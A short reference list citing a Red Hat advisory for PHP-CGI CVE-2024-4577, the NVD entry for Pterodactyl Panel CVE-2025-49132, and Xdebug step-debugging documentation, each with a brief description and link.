- Red Hat — CVE-2024-4577 (argument injection in PHP-CGI; patch-bypass of CVE-2012-1823) — https://access.redhat.com/security/cve/CVE-2024-4577
- NVD — CVE-2025-49132 (Pterodactyl Panel unauthenticated RCE via the pearcmd config-create vector; fixed Panel 1.11.11) — https://nvd.nist.gov/vuln/detail/CVE-2025-49132
- Xdebug documentation — step-debugging and settings (`xdebug.mode`, `xdebug.client_port` 9003 default, `discover_client_host`, `XDEBUG_SESSION_START`) — https://xdebug.org/docs/step_debug
